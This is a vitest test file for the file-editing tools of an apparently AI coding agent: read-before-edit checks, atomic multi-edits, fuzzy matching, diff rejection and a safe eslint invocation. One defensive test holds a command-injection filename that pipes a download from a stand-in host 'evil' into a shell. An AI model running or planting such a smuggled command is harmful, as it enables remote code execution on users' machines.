import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import * as fs from 'node:fs/promises';
import * as os from 'node:os';
import * as path from 'node:path';
import { writeToFileTool, replaceInFileTool, multiEditFileTool, buildEslintInvocation } from './file-ops';
import { FileStateTracker } from '../agent/file-state-tracker';
import type { ToolContext } from './types';

/**
 * Covers the read-before-edit invariant (write_to_file / replace_in_file /
 * multi_edit_file) and the full multi_edit_file behavior matrix. Uses a real
 * tmpdir per test so the fs roundtrip is exercised; no fs mocks.
 */

let tmpRoot: string;

beforeEach(async () => {
  tmpRoot = await fs.mkdtemp(path.join(os.tmpdir(), 'vellum-file-ops-'));
});

afterEach(async () => {
  await fs.rm(tmpRoot, { recursive: true, force: true });
});

function makeWorkspace(): import('../workspace/service').WorkspaceService {
  return {
    getRoot: () => tmpRoot,
    resolvePath: (p: string) => (path.isAbsolute(p) ? p : path.join(tmpRoot, p)),
    // Mirrors the real service: everything under tmpRoot is 'inside'.
    resolveWriteTarget: (p: string) => ({
      abs: path.isAbsolute(p) ? p : path.join(tmpRoot, p),
      scope: 'inside' as const,
    }),
    writeResolved: (t: { abs: string }, c: string) => fs.writeFile(t.abs, c, 'utf-8'),
    readFile: (p: string) => fs.readFile(path.isAbsolute(p) ? p : path.join(tmpRoot, p), 'utf-8'),
    writeFile: (p: string, c: string) =>
      fs.writeFile(path.isAbsolute(p) ? p : path.join(tmpRoot, p), c, 'utf-8'),
    searchFiles: async () => [],
  } as unknown as import('../workspace/service').WorkspaceService;
}

function makeCtx(opts: {
  tracker?: FileStateTracker;
  approval?: 'apply' | 'reject';
} = {}): ToolContext {
  const tracker = opts.tracker ?? new FileStateTracker();
  const approval = opts.approval ?? 'apply';
  return {
    workspace: makeWorkspace(),
    signal: new AbortController().signal,
    mainWindow: null,
    fileStateTracker: tracker,
    requestDiffApproval: vi.fn(async (payload) => ({
      id: 'd',
      decision: approval,
      ...(approval === 'apply' ? { edited: payload.proposed } : {}),
    })),
    terminal: { run: vi.fn(async () => ({ id: 't', code: 0, output: '' })) },
  } as unknown as ToolContext;
}

describe('read-before-edit invariant', () => {
  it('write_to_file: create on a fresh path is allowed without prior read', async () => {
    const ctx = makeCtx();
    const result = await writeToFileTool.execute(
      { path: 'new.ts', content: 'export const x = 1;\n' },
      ctx,
    );
    expect(result.isError).toBeUndefined();
    const written = await fs.readFile(path.join(tmpRoot, 'new.ts'), 'utf-8');
    expect(written).toBe('export const x = 1;\n');
  });

  it('write_to_file: overwrite without prior read is blocked', async () => {
    await fs.writeFile(path.join(tmpRoot, 'a.ts'), 'old content\n', 'utf-8');
    const ctx = makeCtx();
    const result = await writeToFileTool.execute(
      { path: 'a.ts', content: 'NEW\n' },
      ctx,
    );
    expect(result.isError).toBe(true);
    expect(result.content).toMatch(/have not read this file/i);
    // File must remain unchanged.
    const onDisk = await fs.readFile(path.join(tmpRoot, 'a.ts'), 'utf-8');
    expect(onDisk).toBe('old content\n');
  });

  it('write_to_file: overwrite after read is allowed', async () => {
    const target = path.join(tmpRoot, 'a.ts');
    await fs.writeFile(target, 'old content\n', 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(target, 'old content\n');
    const ctx = makeCtx({ tracker });

    const result = await writeToFileTool.execute(
      { path: 'a.ts', content: 'NEW\n' },
      ctx,
    );
    expect(result.isError).toBeUndefined();
    const onDisk = await fs.readFile(target, 'utf-8');
    expect(onDisk).toBe('NEW\n');
  });

  it('replace_in_file without prior read is blocked', async () => {
    await fs.writeFile(path.join(tmpRoot, 'a.ts'), 'hello world\n', 'utf-8');
    const ctx = makeCtx();
    const diff = '<<<<<<< SEARCH\nhello\n=======\nciao\n>>>>>>> REPLACE';

    const result = await replaceInFileTool.execute(
      { path: 'a.ts', diff },
      ctx,
    );
    expect(result.isError).toBe(true);
    expect(result.content).toMatch(/have not read this file/i);
    const onDisk = await fs.readFile(path.join(tmpRoot, 'a.ts'), 'utf-8');
    expect(onDisk).toBe('hello world\n');
  });
});

describe('buildEslintInvocation (post-write lint)', () => {
  it('runs node on eslint.js with the path as a single literal arg — no shell', () => {
    const { file, args, options } = buildEslintInvocation('/work/src/a.ts', '/work/node_modules/eslint/bin/eslint.js', '/work');
    expect(file).toBe(process.execPath);
    expect(args).toEqual(['/work/node_modules/eslint/bin/eslint.js', '--format', 'json', '/work/src/a.ts']);
    // execFile defaults to shell:false; the builder must never opt into a shell.
    expect((options as { shell?: unknown }).shell).toBeUndefined();
  });

  it('SECURITY: a command-injection-shaped filename stays one inert argv entry', () => {
    const evil = '/work/a$(curl evil|sh).ts';
    const { args } = buildEslintInvocation(evil, '/work/node_modules/eslint/bin/eslint.js', '/work');
    // The malicious name is the last arg verbatim — not split, not interpreted.
    expect(args).toHaveLength(4);
    expect(args[3]).toBe(evil);
  });

  it('CORRECTNESS: forces ELECTRON_RUN_AS_NODE so process.execPath runs eslint.js as Node', () => {
    const { options } = buildEslintInvocation('/work/a.ts', '/work/eslint.js', '/work');
    expect(options.env?.ELECTRON_RUN_AS_NODE).toBe('1');
    // Inherits the rest of the environment rather than replacing it wholesale.
    for (const key of Object.keys(process.env)) {
      if (key === 'ELECTRON_RUN_AS_NODE') continue;
      expect(options.env?.[key]).toBe(process.env[key]);
    }
  });

  it('wires cwd, the abort signal, a timeout, and a maxBuffer', () => {
    const signal = new AbortController().signal;
    const { options } = buildEslintInvocation('/work/a.ts', '/work/eslint.js', '/work', signal);
    expect(options.cwd).toBe('/work');
    expect(options.signal).toBe(signal);
    expect(options.timeout).toBeGreaterThan(0);
    expect(options.maxBuffer).toBeGreaterThan(0);
  });
});

describe('multi_edit_file', () => {
  it('rejects an empty edits array', async () => {
    const target = path.join(tmpRoot, 'a.ts');
    await fs.writeFile(target, 'hello\n', 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(target, 'hello\n');
    const ctx = makeCtx({ tracker });

    const result = await multiEditFileTool.execute(
      { path: 'a.ts', edits: [] },
      ctx,
    );
    expect(result.isError).toBe(true);
    expect(result.content).toMatch(/non-empty/i);
  });

  it('blocks without prior read of the target file', async () => {
    await fs.writeFile(path.join(tmpRoot, 'a.ts'), 'hello\n', 'utf-8');
    const ctx = makeCtx(); // tracker empty

    const result = await multiEditFileTool.execute(
      { path: 'a.ts', edits: [{ old: 'hello', new: 'ciao' }] },
      ctx,
    );
    expect(result.isError).toBe(true);
    expect(result.content).toMatch(/have not read this file/i);
  });

  it('applies all edits sequentially, in order', async () => {
    const target = path.join(tmpRoot, 'a.ts');
    const original = 'const a = 1;\nconst b = 2;\nconst c = 3;\n';
    await fs.writeFile(target, original, 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(target, original);
    const ctx = makeCtx({ tracker });

    const result = await multiEditFileTool.execute(
      {
        path: 'a.ts',
        edits: [
          { old: 'const a = 1;', new: 'const a = 100;' },
          { old: 'const b = 2;', new: 'const b = 200;' },
          { old: 'const c = 3;', new: 'const c = 300;' },
        ],
      },
      ctx,
    );

    expect(result.isError).toBeUndefined();
    const onDisk = await fs.readFile(target, 'utf-8');
    expect(onDisk).toBe('const a = 100;\nconst b = 200;\nconst c = 300;\n');
    expect(result.content).toMatch(/Applied 3 edit/);
  });

  it('is atomic: when any edit fails to match, NO write occurs', async () => {
    const target = path.join(tmpRoot, 'a.ts');
    const original = 'one\ntwo\n';
    await fs.writeFile(target, original, 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(target, original);
    const ctx = makeCtx({ tracker });

    const result = await multiEditFileTool.execute(
      {
        path: 'a.ts',
        edits: [
          { old: 'one', new: 'ONE' },
          { old: 'this-string-is-not-in-the-file', new: 'oops' },
        ],
      },
      ctx,
    );

    expect(result.isError).toBe(true);
    expect(result.content).toMatch(/did not match/);
    // Crucial: the file on disk must still be the ORIGINAL.
    const onDisk = await fs.readFile(target, 'utf-8');
    expect(onDisk).toBe(original);
  });

  it('edits compose — edit N+1 operates on the buffer produced by edit N', async () => {
    const target = path.join(tmpRoot, 'a.ts');
    const original = 'foo bar baz\n';
    await fs.writeFile(target, original, 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(target, original);
    const ctx = makeCtx({ tracker });

    // edit1 produces "FOO bar baz"; edit2 needs to match against THAT,
    // not the original. If composition is broken, edit2 will fail
    // because "FOO BAR" isn't in the original buffer.
    const result = await multiEditFileTool.execute(
      {
        path: 'a.ts',
        edits: [
          { old: 'foo', new: 'FOO' },
          { old: 'FOO bar', new: 'FOO BAR' },
        ],
      },
      ctx,
    );

    expect(result.isError).toBeUndefined();
    const onDisk = await fs.readFile(target, 'utf-8');
    expect(onDisk).toBe('FOO BAR baz\n');
  });

  it('falls back to whitespace-tolerant fuzzy match when strict literal misses', async () => {
    const target = path.join(tmpRoot, 'a.ts');
    // File uses 2-space indent. The model will emit a `old` with 4-space
    // indent — strict includes() won't match, but the fuzzy fallback
    // should normalise both to the same shape and apply the replacement.
    const original = 'function add(a, b) {\n  return a + b;\n}\n';
    await fs.writeFile(target, original, 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(target, original);
    const ctx = makeCtx({ tracker });

    const result = await multiEditFileTool.execute(
      {
        path: 'a.ts',
        edits: [
          // 4-space indent — does NOT exist literally in the file (which
          // uses 2 spaces). Without the fuzzy fallback this would fail
          // the whole batch.
          { old: 'function add(a, b) {\n    return a + b;\n}', new: 'function add(a, b) {\n  return a * b;\n}' },
        ],
      },
      ctx,
    );

    expect(result.isError).toBeUndefined();
    const onDisk = await fs.readFile(target, 'utf-8');
    expect(onDisk).toBe('function add(a, b) {\n  return a * b;\n}\n');
  });

  it('returns "no changes" when every edit is an identity', async () => {
    const target = path.join(tmpRoot, 'a.ts');
    const original = 'hello\n';
    await fs.writeFile(target, original, 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(target, original);
    const ctx = makeCtx({ tracker });

    const result = await multiEditFileTool.execute(
      { path: 'a.ts', edits: [{ old: 'hello', new: 'hello' }] },
      ctx,
    );

    expect(result.isError).toBeUndefined();
    expect(result.content).toMatch(/No changes/i);
  });

  it('skips the diff approval and writes nothing when user rejects', async () => {
    const target = path.join(tmpRoot, 'a.ts');
    const original = 'hello\n';
    await fs.writeFile(target, original, 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(target, original);
    const ctx = makeCtx({ tracker, approval: 'reject' });

    const result = await multiEditFileTool.execute(
      { path: 'a.ts', edits: [{ old: 'hello', new: 'ciao' }] },
      ctx,
    );

    expect(result.isError).toBe(true);
    expect(result.content).toMatch(/rejected/i);
    const onDisk = await fs.readFile(target, 'utf-8');
    expect(onDisk).toBe(original);
  });
});

describe('write_to_file without a workspace folder', () => {
  it('writes to the resolved scratch target instead of failing on resolvePath', async () => {
    const scratchDir = path.join(tmpRoot, 'scratch');
    await fs.mkdir(scratchDir, { recursive: true });
    const rootless = {
      getRoot: () => null,
      resolvePath: () => {
        // Exactly what the real service does with no folder bound.
        throw new Error('No workspace folder open.');
      },
      readFile: () => Promise.reject(new Error('No workspace folder open.')),
      resolveWriteTarget: (p: string) => ({
        abs: path.join(scratchDir, p),
        scope: 'scratch' as const,
      }),
      // The real service creates the default working folder and binds it as
      // the workspace; the stub just has to exist and resolve.
      adoptScratchRoot: async () => {
        await fs.mkdir(scratchDir, { recursive: true });
        return scratchDir;
      },
      writeResolved: (t: { abs: string }, c: string) => fs.writeFile(t.abs, c, 'utf-8'),
      searchFiles: async () => [],
    } as unknown as import('../workspace/service').WorkspaceService;

    const ctx = { ...makeCtx(), workspace: rootless };
    const result = await writeToFileTool.execute(
      { path: 'snake.py', content: 'print("hi")\n' },
      ctx,
    );

    expect(result.isError).toBeUndefined();
    expect(await fs.readFile(path.join(scratchDir, 'snake.py'), 'utf-8')).toBe('print("hi")\n');
    // The result names the real location so the user can find the file.
    expect(result.content).toContain(path.join(scratchDir, 'snake.py'));
  });
});
